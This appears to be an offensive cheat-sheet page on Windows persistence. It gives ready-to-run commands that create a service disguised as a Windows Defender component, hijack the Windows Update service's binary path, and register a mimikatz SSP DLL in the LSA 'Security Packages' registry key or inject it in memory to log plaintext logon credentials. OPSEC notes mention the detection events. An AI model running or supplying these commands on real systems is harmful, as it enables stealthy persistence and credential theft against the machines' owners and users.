# Windows: Service and SSP Persistence

### Service Creation

```powershell
# Create a persistent service
sc create "WinDefHealthSvc" binpath= "C:\Windows\Temp\svc.exe" start= auto obj= LocalSystem
sc description "WinDefHealthSvc" "Windows Defender Health Service Monitor"
sc start "WinDefHealthSvc"

# Modify an existing service (riskier, breaks legitimate service)
sc config "wuauserv" binpath= "cmd /c C:\Windows\Temp\svc.exe & C:\Windows\System32\svchost.exe -k netsvcs -p"
```

### Security Support Provider (SSP) DLL

An SSP DLL is loaded by LSASS at boot and receives plaintext credentials
for every interactive logon. This is a powerful credential harvesting
persistence mechanism.

```powershell
# Copy SSP DLL to System32
copy mimilib.dll C:\Windows\System32\

# Register the SSP (persists across reboots)
reg add "HKLM\System\CurrentControlSet\Control\Lsa" /v "Security Packages" /t REG_MULTI_SZ /d "kerberos\0msv1_0\0schannel\0wdigest\0tspkg\0pku2u\0mimilib" /f

# In-memory SSP injection (does not survive reboot without registry key)
# Using mimikatz:
misc::memssp
# Credentials logged to C:\Windows\System32\mimilsa.log
```

OPSEC note: SSP persistence requires admin privileges and modifies LSASS.
Credential Guard blocks this entirely. Event 4622 (security package loaded)
fires when a new SSP is registered.

---
